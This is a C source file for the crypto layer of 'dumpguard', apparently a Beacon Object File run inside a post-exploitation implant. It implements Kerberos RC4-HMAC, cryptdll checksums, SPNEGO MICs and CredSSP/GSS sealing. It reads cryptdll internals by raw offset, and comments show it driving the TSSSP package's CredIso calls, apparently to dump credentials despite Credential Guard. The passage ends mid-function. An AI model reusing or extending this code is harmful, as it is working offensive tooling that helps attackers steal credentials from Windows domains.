//dgb_crypto.c - dumpguard crypto layer for bof


#include "beacon.h"
#include "dgb_crypto.h"
#include "dgb_api.h"


//global credssp context

static int g_credssp_etype = 0;
static uint8_t g_credssp_key[32] = {0};
static uint32_t g_credssp_keylen = 0;
//acceptor GSS SND_SEQ domain. seeded per run from the round-2 AP-REP
//sequence number + 1 (DgbCredsspInitSeq, dgb_server.c), then consumed and
//advanced by every DgbCredsspWrap (kerbtgs needs multiple seals per session;
//the TSSSP package replay-checks it). zero init - no constant seed value
static uint64_t g_credssp_seq = 0;

//per-run reset (go_impl): session key material must not persist in the BOF
//image between inline-execute runs in the same beacon
void DgbCredsspResetState(void)
{
    MSVCRT$memset(g_credssp_key, 0, sizeof(g_credssp_key));
    g_credssp_etype = 0;
    g_credssp_keylen = 0;
    g_credssp_seq = 0;
}


//byte swapping helpers

static inline uint16_t swap16(uint16_t v) {
    return (v >> 8) | (v << 8);
}

static inline uint64_t swap64(uint64_t v) {
    return ((v & 0x00000000000000FFULL) << 56) |
           ((v & 0x000000000000FF00ULL) << 40) |
           ((v & 0x0000000000FF0000ULL) << 24) |
           ((v & 0x00000000FF000000ULL) << 8)  |
           ((v & 0x000000FF00000000ULL) >> 8)  |
           ((v & 0x0000FF0000000000ULL) >> 24) |
           ((v & 0x00FF000000000000ULL) >> 40) |
           ((v & 0xFF00000000000000ULL) >> 56);
}


//plain etype mapping for gss wrap

static int get_plain_etype(int etype) {
    switch (etype) {
    case 17: return (int)ETYPE_aes128_plain;
    case 18: return (int)ETYPE_aes256_plain;
    default: return 0;
    }
}


//checksum type mapping

static BOOL get_checksum_type(int etype, KERB_CTYPE* outCtype) {
    switch (etype) {
    case 17: *outCtype = CTYPE_hmac_sha_96_aes128_ki; return TRUE;
    case 18: *outCtype = CTYPE_hmac_sha_96_aes256_ki; return TRUE;
    default: return FALSE;
    }
}

static BOOL get_sign_checksum_type(int etype, KERB_CTYPE* outCtype) {
    switch (etype) {
    case 17: *outCtype = CTYPE_hmac_sha_96_aes128; return TRUE;
    case 18: *outCtype = CTYPE_hmac_sha_96_aes256; return TRUE;
    default: return FALSE;
    }
}


// ============================================================
//RC4-HMAC (RFC 4757, etype 23) - native via BCrypt.
//wire: checksum[16] || RC4(confounder[8] || data)
//  ki = HMAC-MD5(key, LE32(msusage)); cksum = HMAC(ki, confounder||plain);
//  ke = HMAC(ki, cksum); rc4 with ke
//usage mapping (impacket/kekeo rule): 3 -> 8, 23 -> 13, else verbatim
// ============================================================

//hmac-md5 one-shot over up to three parts (bcrypt hmac)

static BOOL dgb_hmac_md5(const uint8_t* key, uint32_t keyLen,
                        const uint8_t* p1, uint32_t l1,
                        const uint8_t* p2, uint32_t l2,
                        const uint8_t* p3, uint32_t l3,
                        uint8_t* out16)
{
    BCRYPT_ALG_HANDLE hAlg = NULL;
    if (DgbBCryptOpenAlgorithmProvider(&hAlg, L"MD5", NULL, BCRYPT_ALG_HANDLE_HMAC_FLAG) < 0 || !hAlg) return FALSE;

    BOOL ok = FALSE;
    BCRYPT_HASH_HANDLE hHash = NULL;
    if (DgbBCryptCreateHash(hAlg, &hHash, NULL, 0, (PUCHAR)key, keyLen, 0) >= 0 && hHash) {
        NTSTATUS st = 0;
        if (p1 && l1) st = DgbBCryptHashData(hHash, (PUCHAR)p1, l1, 0);
        if (st >= 0 && p2 && l2) st = DgbBCryptHashData(hHash, (PUCHAR)p2, l2, 0);
        if (st >= 0 && p3 && l3) st = DgbBCryptHashData(hHash, (PUCHAR)p3, l3, 0);
        if (st >= 0 && DgbBCryptFinishHash(hHash, out16, 16, 0) >= 0) ok = TRUE;
        DgbBCryptDestroyHash(hHash);
    }
    DgbBCryptCloseAlgorithmProvider(hAlg, 0);
    return ok;
}

//rc4 single-shot via cng (symmetric; a fresh key handle per message means a
//fresh keystream each call)

static BOOL dgb_rc4(const uint8_t* key, uint32_t keyLen, uint8_t* data, uint32_t len)
{
    if (!g_api.pBCryptGenerateSymmetricKey || !g_api.pBCryptDecrypt || !g_api.pBCryptDestroyKey) return FALSE;

    BCRYPT_ALG_HANDLE hAlg = NULL;
    if (DgbBCryptOpenAlgorithmProvider(&hAlg, L"RC4", NULL, 0) < 0 || !hAlg) return FALSE;

    BOOL ok = FALSE;
    BCRYPT_KEY_HANDLE hKey = NULL;
    if (g_api.pBCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, (PUCHAR)key, keyLen, 0) >= 0 && hKey) {
        ULONG outLen = 0;
        if (g_api.pBCryptDecrypt(hKey, data, len, NULL, NULL, 0, data, len, &outLen, 0) >= 0) ok = TRUE;
        g_api.pBCryptDestroyKey(hKey);
    }
    DgbBCryptCloseAlgorithmProvider(hAlg, 0);
    return ok;
}

static void rc4_usage_le(uint32_t ku, uint8_t* out4)
{
    if (ku == 3) ku = 8;        //AS-REP enc-part per rfc 4757 table
    else if (ku == 23) ku = 13; //(kept for completeness)
    out4[0] = (uint8_t)(ku & 0xFF);
    out4[1] = (uint8_t)((ku >> 8) & 0xFF);
    out4[2] = (uint8_t)((ku >> 16) & 0xFF);
    out4[3] = (uint8_t)((ku >> 24) & 0xFF);
}

BOOL DgbRc4HmacDecrypt(
    KERB_KEY_USAGE keyUsage,
    const DGB_BUFFER* key,
    const DGB_BUFFER* cipher,
    DGB_BUFFER* plain)
{
    DgbBufClear(plain);
    if (!key || key->length != 16 || !cipher || cipher->length < 24) return FALSE;

    DGB_DBG("[DGB] rc4-hmac decrypt: usage=%d key-len=%u cipher-len=%u", (int)keyUsage, key->length, cipher->length);

    uint8_t usageLE[4];
    rc4_usage_le((uint32_t)keyUsage, usageLE);

    //ki = HMAC(key, usage); ke = HMAC(ki, received checksum)
    uint8_t k1[16], ke[16];
    if (!dgb_hmac_md5(key->data, 16, usageLE, 4, NULL, 0, NULL, 0, k1)) return FALSE;
    if (!dgb_hmac_md5(k1, 16, cipher->data, 16, NULL, 0, NULL, 0, ke)) return FALSE;

    //decrypt confounder||data as one rc4 stream
    uint32_t dataLen = cipher->length - 16;
    uint8_t* dec = (uint8_t*)LocalAlloc(LMEM_FIXED, dataLen);
    if (!dec) return FALSE;
    MSVCRT$memcpy(dec, cipher->data + 16, dataLen);

    BOOL ok = dgb_rc4(ke, 16, dec, dataLen);

    if (ok) {
        //verify: checksum == HMAC(k1, decrypted confounder||data)
        uint8_t exp[16];
        if (dgb_hmac_md5(k1, 16, dec, dataLen, NULL, 0, NULL, 0, exp) &&
            MSVCRT$memcmp(exp, cipher->data, 16) == 0) {
            DgbBufInit(plain, dataLen - 8);
            DgbBufAppend(plain, dec + 8, dataLen - 8);  //strip the confounder
            ok = (plain->length == dataLen - 8);
            if (!ok) DGB_DBG("[DGB] rc4-hmac: could not allocate the output buffer");
        } else {
            DGB_DBG("[DGB] rc4-hmac: checksum mismatch (incorrect key?)");
            ok = FALSE;
        }
    } else {
        DGB_DBG("[DGB] rc4-hmac: rc4 keystream step unsuccessful");
    }

    MSVCRT$memset(dec, 0, dataLen);
    LocalFree(dec);
    DGB_DBG("[DGB] rc4-hmac decrypt => %d (%u bytes)", ok, plain->length);
    return ok;
}

BOOL DgbRc4HmacEncrypt(
    KERB_KEY_USAGE keyUsage,
    const DGB_BUFFER* key,
    const DGB_BUFFER* plain,
    DGB_BUFFER* cipher)
{
    DgbBufClear(cipher);
    if (!key || key->length != 16 || !plain || plain->length == 0) return FALSE;

    DGB_DBG("[DGB] rc4-hmac encrypt: usage=%d plain-len=%u", (int)keyUsage, plain->length);

    uint8_t usageLE[4];
    rc4_usage_le((uint32_t)keyUsage, usageLE);

    uint8_t k1[16], cksum[16], ke[16];
    if (!dgb_hmac_md5(key->data, 16, usageLE, 4, NULL, 0, NULL, 0, k1)) return FALSE;

    uint8_t conf[8];
    if (!DgbGenRandom(conf, 8)) {
        //never emit a constant confounder: an RNG failure fails the encrypt
        return FALSE;
    }

    //checksum = HMAC(k1, confounder || plaintext); ke = HMAC(k1, checksum)
    if (!dgb_hmac_md5(k1, 16, conf, 8, plain->data, plain->length, NULL, 0, cksum)) return FALSE;
    if (!dgb_hmac_md5(k1, 16, cksum, 16, NULL, 0, NULL, 0, ke)) return FALSE;

    uint32_t dataLen = 8 + plain->length;
    uint8_t* enc = (uint8_t*)LocalAlloc(LMEM_FIXED, dataLen);
    if (!enc) return FALSE;
    MSVCRT$memcpy(enc, conf, 8);
    MSVCRT$memcpy(enc + 8, plain->data, plain->length);

    BOOL ok = dgb_rc4(ke, 16, enc, dataLen);
    if (ok) {
        DgbBufInit(cipher, 16 + dataLen);
        DgbBufAppend(cipher, cksum, 16);
        DgbBufAppend(cipher, enc, dataLen);
        ok = (cipher->length == 16 + dataLen);
    }

    MSVCRT$memset(enc, 0, dataLen);
    LocalFree(enc);
    DGB_DBG("[DGB] rc4-hmac encrypt => %d (%u bytes)", ok, cipher->length);
    return ok;
}


//kerberos checksum (via cryptdll)

BOOL DgbKrbChecksum(
    KERB_CTYPE ctype,
    KERB_KEY_USAGE keyUsage,
    const uint8_t* key, uint32_t keyLen,
    const uint8_t* const* bufs,
    const uint32_t* lens,
    uint32_t nbufs,
    DGB_BUFFER* outChecksum)
{
    DGB_DBG("[DGB] krb-checksum: ctype=%d usage=%d key-len=%d buffers=%d",
        ctype, keyUsage, keyLen, nbufs);

    DgbBufClear(outChecksum);
    if (!key || keyLen == 0) return FALSE;

    KERB_CHECKSUM_ENGINE* pCk = NULL;
    NTSTATUS st = DgbCDLocateCheckSum((int32_t)ctype, &pCk);
    DGB_DBG("[DGB] krb-checksum: CDLocateCheckSum => 0x%08X (pCk=%p)", st, pCk);
    if (st < 0 || !pCk) {
        return FALSE;
    }

    //function pointers from checksum engine
    typedef LONG (WINAPI *PFN_InitializeEx)(const BYTE* Key, LONG KeySize, KERB_KEY_USAGE KeyUsage, PVOID* Context);
    typedef LONG (WINAPI *PFN_Sum)(PVOID Context, LONG Size, const BYTE* Buffer);
    typedef LONG (WINAPI *PFN_Finalize)(PVOID Context, BYTE* Buffer);
    typedef LONG (WINAPI *PFN_Finish)(PVOID* Context);

    PFN_InitializeEx fnInitEx = (PFN_InitializeEx)pCk->InitializeEx;
    PFN_Sum fnSum = (PFN_Sum)pCk->Sum;
    PFN_Finalize fnFinalize = (PFN_Finalize)pCk->Finalize;
    PFN_Finish fnFinish = (PFN_Finish)pCk->Finish;

    DGB_DBG("[DGB] krb-checksum: init-ex=%p sum=%p finalize=%p finish=%p",
        fnInitEx, fnSum, fnFinalize, fnFinish);

    if (!fnInitEx || !fnSum || !fnFinalize || !fnFinish) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] krb-checksum: a function pointer is missing");
        return FALSE;
    }

    PVOID ctx = NULL;
    DGB_DBG("[DGB] krb-checksum: invoking fnInitEx");
    st = fnInitEx(key, (LONG)keyLen, keyUsage, &ctx);
    DGB_DBG("[DGB] krb-checksum: fnInitEx => 0x%08X (ctx=%p)", st, ctx);
    if (st < 0 || !ctx) {
        return FALSE;
    }

    //sum all buffers
    for (uint32_t i = 0; i < nbufs; ++i) {
        if (bufs[i] && lens[i] > 0) {
            DGB_DBG("[DGB] krb-checksum: fnSum on buffer %d (len=%d)", i, lens[i]);
            st = fnSum(ctx, (LONG)lens[i], bufs[i]);
            DGB_DBG("[DGB] krb-checksum: fnSum => 0x%08X", st);
            if (st < 0) {
                fnFinish(&ctx);
                return FALSE;
            }
        }
    }

    //allocate output
    if (!DgbBufResize(outChecksum, pCk->CheckSumSize) || !outChecksum->data) {
        fnFinish(&ctx);
        return FALSE;
    }
    st = fnFinalize(ctx, outChecksum->data);
    fnFinish(&ctx);

    if (st < 0) {
        DgbBufClear(outChecksum);
        return FALSE;
    }

    return TRUE;
}


//aes hmac-sha1-96 signing

BOOL DgbKrbSign(
    int etype,
    const uint8_t* key, uint32_t keyLen,
    KERB_KEY_USAGE keyUsage,
    const uint8_t* data1, uint32_t len1,
    const uint8_t* data2, uint32_t len2,
    uint8_t out20[20])
{
    DGB_DBG("[DGB] krb-sign: etype=%d key-len=%d usage=%d len1=%d len2=%d",
        etype, keyLen, keyUsage, len1, len2);

    if (!out20 || !key || keyLen == 0) return FALSE;

    KERB_CTYPE ctype;
    if (!get_sign_checksum_type(etype, &ctype)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] krb-sign: unsupported etype");
        return FALSE;
    }
    DGB_DBG("[DGB] krb-sign: ctype=%d", ctype);

    const uint8_t* bufs[2] = { data1, data2 };
    const uint32_t lens[2] = { len1, len2 };

    DGB_BUFFER cksum = {0};
    DgbBufInit(&cksum, 32);

    DGB_DBG("[DGB] krb-sign: invoking DgbKrbChecksum");
    BOOL ok = DgbKrbChecksum(ctype, keyUsage, key, keyLen, bufs, lens, 2, &cksum);
    DGB_DBG("[DGB] krb-sign: DgbKrbChecksum => %d", ok);
    if (!ok) {
        DgbBufFree(&cksum);
        return FALSE;
    }

    //zero-pad to 20 bytes
    MSVCRT$memset(out20, 0, 20);
    uint32_t toCopy = (cksum.length < 20) ? cksum.length : 20;
    MSVCRT$memcpy(out20, cksum.data, toCopy);

    DgbBufFree(&cksum);
    return TRUE;
}


//spnego mechlistmic (rfc4121)

BOOL DgbSpnegoMakeMic(
    int etype,
    const uint8_t* acceptorSubkey, uint32_t keyLen,
    uint64_t seqNoBE,
    const uint8_t* mechlistDer, uint32_t mechlistLen,
    DGB_BUFFER* micTokenOut)
{
    DgbBufClear(micTokenOut);
    if (!acceptorSubkey || keyLen == 0 || !mechlistDer || mechlistLen == 0) return FALSE;

    //build mic header 16 bytes
    uint8_t hdr[16] = {0};
    hdr[0] = 0x04;
    hdr[1] = 0x04;
    hdr[2] = 0x05;  //sentbyacceptor | acceptorsubkey
    hdr[3] = 0xFF;
    hdr[4] = 0xFF;
    hdr[5] = 0xFF;
    hdr[6] = 0xFF;
    hdr[7] = 0xFF;

    //seq number big-endian in bytes 8-15
    //msb at hdr[8] lsb at hdr[15]
    int i;
    for (i = 0; i < 8; ++i) {
        hdr[15 - i] = (uint8_t)((seqNoBE >> (8 * i)) & 0xFF);
    }

    //debug show mic header
    DGB_DBG("[DGB] make-mic: header=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        hdr[0], hdr[1], hdr[2], hdr[3], hdr[4], hdr[5], hdr[6], hdr[7],
        hdr[8], hdr[9], hdr[10], hdr[11], hdr[12], hdr[13], hdr[14], hdr[15]);

    //sign mechlist || header
    uint8_t mac20[20];
    DGB_DBG("[DGB] make-mic: invoking KrbSign (etype=%d key-len=%d mech-len=%d usage=%d)",
        etype, keyLen, mechlistLen, KU_KgUsageAcceptorSign);
    if (!DgbKrbSign(etype, acceptorSubkey, keyLen, KU_KgUsageAcceptorSign,
                   mechlistDer, mechlistLen, hdr, 16, mac20)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] make-mic: KrbSign unsuccessful");
        return FALSE;
    }
    //debug show mac output
    DGB_DBG("[DGB] make-mic: mac[0:12]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        mac20[0], mac20[1], mac20[2], mac20[3], mac20[4], mac20[5],
        mac20[6], mac20[7], mac20[8], mac20[9], mac20[10], mac20[11]);

    //output 16-byte header + 12-byte checksum = 28 bytes
    DgbBufInit(micTokenOut, 28);
    DgbBufAppend(micTokenOut, hdr, 16);
    DgbBufAppend(micTokenOut, mac20, 12);

    return TRUE;
}


//sha-256 (via bcrypt)

BOOL DgbSha256(const uint8_t* data, uint32_t len, DGB_BUFFER* out32)
{
    DGB_DBG("[DGB] sha256: begin (len=%u)", len);
    DgbBufClear(out32);

    BCRYPT_ALG_HANDLE hAlg = NULL;
    DGB_DBG("[DGB] sha256: opening the algorithm provider");
    NTSTATUS st = DgbBCryptOpenAlgorithmProvider(&hAlg, L"SHA256", NULL, 0);
    DGB_DBG("[DGB] sha256: open-provider => 0x%08X (hAlg=%p)", st, hAlg);
    if (st < 0 || !hAlg) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] sha256: provider open unsuccessful");
        return FALSE;
    }

    DWORD objLen = 0, cbData = 0, hashLen = 0;
    st = DgbBCryptGetProperty(hAlg, L"ObjectLength", (PUCHAR)&objLen, sizeof(objLen), &cbData, 0);
    DGB_DBG("[DGB] sha256: ObjectLength query => 0x%08X (obj-len=%u)", st, objLen);
    if (st < 0) {
        DgbBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }

    st = DgbBCryptGetProperty(hAlg, L"HashDigestLength", (PUCHAR)&hashLen, sizeof(hashLen), &cbData, 0);
    DGB_DBG("[DGB] sha256: HashDigestLength query => 0x%08X (hash-len=%u)", st, hashLen);
    if (st < 0 || !hashLen) {
        DgbBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }

    uint8_t* hashObj = (uint8_t*)LocalAlloc(LMEM_FIXED, objLen);
    DGB_DBG("[DGB] sha256: hash object allocated at %p", hashObj);
    if (!hashObj) {
        DgbBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }

    BCRYPT_HASH_HANDLE hHash = NULL;
    DGB_DBG("[DGB] sha256: creating the hash");
    st = DgbBCryptCreateHash(hAlg, &hHash, hashObj, objLen, NULL, 0, 0);
    DGB_DBG("[DGB] sha256: create-hash => 0x%08X (hHash=%p)", st, hHash);
    if (st < 0 || !hHash) {
        LocalFree(hashObj);
        DgbBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }

    if (data && len > 0) {
        DGB_DBG("[DGB] sha256: hashing data");
        st = DgbBCryptHashData(hHash, (PUCHAR)data, len, 0);
        DGB_DBG("[DGB] sha256: hash-data => 0x%08X", st);
        if (st < 0) {
            DgbBCryptDestroyHash(hHash);
            LocalFree(hashObj);
            DgbBCryptCloseAlgorithmProvider(hAlg, 0);
            return FALSE;
        }
    }

    DgbBufInit(out32, hashLen);
    if (!DgbBufResize(out32, hashLen) || !out32->data) {
        DgbBCryptDestroyHash(hHash);
        LocalFree(hashObj);
        DgbBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }
    DGB_DBG("[DGB] sha256: finishing the hash");
    st = DgbBCryptFinishHash(hHash, out32->data, hashLen, 0);
    DGB_DBG("[DGB] sha256: finish-hash => 0x%08X", st);

    DgbBCryptDestroyHash(hHash);
    LocalFree(hashObj);
    DgbBCryptCloseAlgorithmProvider(hAlg, 0);

    if (st < 0) {
        DgbBufClear(out32);
        return FALSE;
    }

    DGB_DBG("[DGB] sha256: done");
    return TRUE;
}


//credssp binding hash

BOOL DgbCredsspBindingHash(
    const uint8_t* clientNonce, uint32_t nonceLen,
    const uint8_t* certPubkey, uint32_t pubkeyLen,
    BOOL isClient,
    DGB_BUFFER* outHash)
{
    DGB_DBG("[DGB] binding-hash: begin");
    DgbBufClear(outHash);

    const char* label = isClient
        ? "CredSSP Client-To-Server Binding Hash"
        : "CredSSP Server-To-Client Binding Hash";
    uint32_t labelLen = MSVCRT$strlen(label) + 1;  //include null terminator
    DGB_DBG("[DGB] binding-hash: label '%s' (len=%u)", label, labelLen);

    //build buffer label || nonce || pubkey
    DGB_BUFFER buf = {0};
    DgbBufInit(&buf, labelLen + nonceLen + pubkeyLen);
    DGB_DBG("[DGB] binding-hash: label appended");
    DgbBufAppend(&buf, (const uint8_t*)label, labelLen);
    if (clientNonce && nonceLen > 0) {
        DGB_DBG("[DGB] binding-hash: nonce appended");
        DgbBufAppend(&buf, clientNonce, nonceLen);
    }
    if (certPubkey && pubkeyLen > 0) {
        DGB_DBG("[DGB] binding-hash: public key appended");
        DgbBufAppend(&buf, certPubkey, pubkeyLen);
    }

    DGB_DBG("[DGB] binding-hash: hashing %u bytes", buf.length);
    BOOL ok = DgbSha256(buf.data, buf.length, outHash);
    DGB_DBG("[DGB] binding-hash: DgbSha256 => %d", ok);
    DgbBufFree(&buf);
    return ok;
}


//credssp context managment

BOOL DgbCredsspSetContext(int etype, const uint8_t* key, uint32_t keyLen)
{
    if (etype != 17 && etype != 18) return FALSE;
    if (!key || keyLen == 0 || keyLen > 32) return FALSE;

    g_credssp_etype = etype;
    MSVCRT$memcpy(g_credssp_key, key, keyLen);
    g_credssp_keylen = keyLen;
    return TRUE;
}

void DgbCredsspInitSeq(uint64_t seq)
{
    g_credssp_seq = seq;
}

uint64_t DgbCredsspGetSeq(void)
{
    return g_credssp_seq;
}


//gss wrap header builder

static void build_wrap_header(
    uint8_t flags,
    uint16_t extraCount,
    uint16_t rotationCount,
    uint64_t seqBE,
    uint8_t out[16])
{
    out[0] = 0x05;
    out[1] = 0x04;
    out[2] = flags;
    out[3] = 0xFF;

    out[4] = (uint8_t)(extraCount >> 8);
    out[5] = (uint8_t)(extraCount & 0xFF);

    out[6] = (uint8_t)(rotationCount >> 8);
    out[7] = (uint8_t)(rotationCount & 0xFF);

    for (int i = 0; i < 8; ++i) {
        out[8 + i] = (uint8_t)((seqBE >> (56 - 8 * i)) & 0xFF);
    }
}


//transform seal buffer (cryptdll encryptplain/decryptplain)

BOOL DgbCredsspTransformSealBuffer(
    int plainEtype,
    const uint8_t* key, uint32_t keyLen,
    KERB_KEY_USAGE keyUsage,
    const uint8_t* confIn, uint32_t confLen,
    const uint8_t* dataIn, uint32_t dataLen,
    const uint8_t* hdrIn, uint32_t hdrLen,
    BOOL encrypt,
    DGB_BUFFER* confOut,
    DGB_BUFFER* dataOut,
    DGB_BUFFER* hdrOut)
{
    DgbBufClear(confOut);
    DgbBufClear(dataOut);
    DgbBufClear(hdrOut);

    if (!key || keyLen == 0) return FALSE;
    if (confLen != 16 || hdrLen != 16) return FALSE;

    //locate encryption system
    KERB_ECRYPT* pCs = NULL;
    NTSTATUS st = DgbCDLocateCSystem(plainEtype, &pCs);
    if (st < 0 || !pCs) {
        return FALSE;
    }

    //function pointers use correct byte offsets for kerb_ecrypt_native structure
    //layout on x64:
    //   0-31: Various int/uint fields (8 x 4 bytes = 32)
    //  32: AlgorithmName (8 bytes)
    //  40: Initialize (8 bytes)
    //  48: Encrypt (8 bytes)
    //  56: Decrypt (8 bytes)
    //  64: Finish (8 bytes)
    //  72: HashPassword (8 bytes)
    //  80: RandomKey (8 bytes)
    //  88: Control (8 bytes)
    //  96: EncryptPlain (8 bytes)
    // 104: DecryptPlain (8 bytes)
    typedef LONG (WINAPI *PFN_Initialize)(uint8_t* Key, int KeySize, uint32_t KeyUsage, void** Context);
    typedef LONG (WINAPI *PFN_EncryptPlain)(void* Context, int TrailerSize, int DataSize, uint8_t* Data);
    typedef LONG (WINAPI *PFN_DecryptPlain)(void* Context, int TrailerSize, int DataSize, uint8_t* Data);
    typedef LONG (WINAPI *PFN_Finish)(void** Context);

    uint8_t* base = (uint8_t*)pCs;
    PFN_Initialize fnInit = *(PFN_Initialize*)(base + 40);
    PFN_Finish fnFinish = *(PFN_Finish*)(base + 64);
    PFN_EncryptPlain fnEncrypt = *(PFN_EncryptPlain*)(base + 96);
    PFN_DecryptPlain fnDecrypt = *(PFN_DecryptPlain*)(base + 104);

    if (!fnInit || !fnEncrypt || !fnDecrypt || !fnFinish) {
        return FALSE;
    }

    //get key size from structure at byte offset 12
    uint32_t keySize = *(uint32_t*)(base + 12);
    if ((int)keyLen != (int)keySize) {
        return FALSE;
    }

    //init context
    void* ctx = NULL;
    DGB_DBG("[DGB] tsb: plain-etype=%d key-len=%u key-usage=%u conf-len=%u data-len=%u hdr-len=%u",
        plainEtype, keyLen, keyUsage, confLen, dataLen, hdrLen);
    st = fnInit((uint8_t*)key, (int)keyLen, (uint32_t)keyUsage, &ctx);
    if (st < 0 || !ctx) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] tsb: fnInit unsuccessful (0x%08X)", (uint32_t)st);
        return FALSE;
    }
    DGB_DBG("[DGB] tsb: fnInit succeeded (ctx=%p)", ctx);

    //build crypto buffer conf || data || header
    uint32_t totalLen = confLen + dataLen + hdrLen;
    uint8_t* cryptoBuf = (uint8_t*)LocalAlloc(LMEM_FIXED, totalLen);
    if (!cryptoBuf) {
        fnFinish(&ctx);
        return FALSE;
    }

    MSVCRT$memcpy(cryptoBuf, confIn, confLen);
    MSVCRT$memcpy(cryptoBuf + confLen, dataIn, dataLen);
    MSVCRT$memcpy(cryptoBuf + confLen + dataLen, hdrIn, hdrLen);

    int cryptoTrailer = (int)(totalLen - confLen);
    int blockSize = (int)*(uint32_t*)(base + 4);  //blocksize at offset 4

    //first pass
    int status;
    if (encrypt) {
        status = fnEncrypt(ctx, cryptoTrailer, (int)hdrLen, cryptoBuf);
    } else {
        status = fnDecrypt(ctx, cryptoTrailer, (int)hdrLen, cryptoBuf);
    }

    if (status < 0) {
        fnFinish(&ctx);
        LocalFree(cryptoBuf);
        return FALSE;
    }

    //process remaining blocks
    while (cryptoTrailer > 0) {
        if (cryptoTrailer < blockSize) {
            fnFinish(&ctx);
            LocalFree(cryptoBuf);
            return FALSE;
        }

        int offset = (int)totalLen - cryptoTrailer;

        if (cryptoTrailer <= 2 * blockSize) {
            //final blocks
            uint8_t* temp = (uint8_t*)LocalAlloc(LMEM_FIXED, cryptoTrailer);
            if (!temp) {
                fnFinish(&ctx);
                LocalFree(cryptoBuf);
                return FALSE;
            }
            MSVCRT$memcpy(temp, cryptoBuf + offset, cryptoTrailer);

            if (encrypt) {
                status = fnEncrypt(ctx, 0, cryptoTrailer, temp);
            } else {
                status = fnDecrypt(ctx, 0, cryptoTrailer, temp);
            }

            if (status < 0) {
                LocalFree(temp);
                fnFinish(&ctx);
                LocalFree(cryptoBuf);
                return FALSE;
            }

            MSVCRT$memcpy(cryptoBuf + offset, temp, cryptoTrailer);
            LocalFree(temp);
            cryptoTrailer = 0;
        } else {
            //process one block
            uint8_t* temp = (uint8_t*)LocalAlloc(LMEM_FIXED, blockSize);
            if (!temp) {
                fnFinish(&ctx);
                LocalFree(cryptoBuf);
                return FALSE;
            }
            MSVCRT$memcpy(temp, cryptoBuf + offset, blockSize);

            if (encrypt) {
                status = fnEncrypt(ctx, cryptoTrailer, blockSize, temp);
            } else {
                status = fnDecrypt(ctx, cryptoTrailer, blockSize, temp);
            }

            if (status < 0) {
                LocalFree(temp);
                fnFinish(&ctx);
                LocalFree(cryptoBuf);
                return FALSE;
            }

            MSVCRT$memcpy(cryptoBuf + offset, temp, blockSize);
            LocalFree(temp);
            cryptoTrailer -= blockSize;
        }
    }

    fnFinish(&ctx);

    //extract results
    DgbBufInit(confOut, confLen);
    DgbBufAppend(confOut, cryptoBuf, confLen);

    DgbBufInit(dataOut, dataLen);
    DgbBufAppend(dataOut, cryptoBuf + confLen, dataLen);

    DgbBufInit(hdrOut, hdrLen);
    DgbBufAppend(hdrOut, cryptoBuf + confLen + dataLen, hdrLen);

    LocalFree(cryptoBuf);
    return TRUE;
}


//credssp wrap

BOOL DgbCredsspWrap(const DGB_BUFFER* plain, DGB_BUFFER* tokenOut)
{
    DgbBufClear(tokenOut);

    if (g_credssp_keylen == 0 || g_credssp_etype == 0) return FALSE;
    if (!plain || plain->length == 0) return FALSE;

    int etype = g_credssp_etype;
    uint8_t flags = GSS_FLAG_SENT_BY_ACCEPTOR | GSS_FLAG_SEALED | GSS_FLAG_ACCEPTOR_SUBKEY;  // 0x07

    //debug dump all wrap inputs
    DGB_DBG("[DGB] wrap: etype=%d key-len=%u plain-len=%u seq=0x%08X%08X",
        etype, g_credssp_keylen, plain->length,
        (uint32_t)(g_credssp_seq >> 32), (uint32_t)(g_credssp_seq & 0xFFFFFFFF));
    if (g_credssp_keylen >= 16) {
        DGB_DBG("[DGB] wrap key[0:16]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
            g_credssp_key[0], g_credssp_key[1], g_credssp_key[2], g_credssp_key[3],
            g_credssp_key[4], g_credssp_key[5], g_credssp_key[6], g_credssp_key[7],
            g_credssp_key[8], g_credssp_key[9], g_credssp_key[10], g_credssp_key[11],
            g_credssp_key[12], g_credssp_key[13], g_credssp_key[14], g_credssp_key[15]);
    }
    if (plain->length >= 16) {
        DGB_DBG("[DGB] wrap plain[0:16]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
            plain->data[0], plain->data[1], plain->data[2], plain->data[3],
            plain->data[4], plain->data[5], plain->data[6], plain->data[7],
            plain->data[8], plain->data[9], plain->data[10], plain->data[11],
            plain->data[12], plain->data[13], plain->data[14], plain->data[15]);
    }

    //acceptor GSS SND_SEQ: the reference increments its acceptor sequence on
    //EVERY seal (kerb_server.c:232 signature.header.sequence_number =
    //_byteswap_uint64(context->acceptor_seq++)). the TSSSP package replay-
    //checks it - a reused seq on the second CredIso call fails with
    //SEC_E_MESSAGE_ALTERED
    uint64_t seq = g_credssp_seq;

    uint8_t hdrCrypto[16], hdrWire[16];
    build_wrap_header(flags, 0, 0,      seq, hdrCrypto);
    build_wrap_header(flags, 0, 0x001C, seq, hdrWire);

    //random confounder per wrap
    uint8_t conf[16] = {0};
    if (!DgbGenRandom(conf, 16)) {
        //never emit a constant confounder: an RNG failure fails the wrap
        return FALSE;
    }

    int plainEtype = get_plain_etype(etype);
    if (!plainEtype) return FALSE;
    DGB_DBG("[DGB] wrap: plain-etype=%d (0x%08X)", plainEtype, (uint32_t)plainEtype);

    DGB_BUFFER confOut = {0}, dataOut = {0}, hdrOut = {0};

    //debug show hdrCrypto should have RRC=0
    DGB_DBG("[DGB] wrap header-crypto=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        hdrCrypto[0], hdrCrypto[1], hdrCrypto[2], hdrCrypto[3],
        hdrCrypto[4], hdrCrypto[5], hdrCrypto[6], hdrCrypto[7],
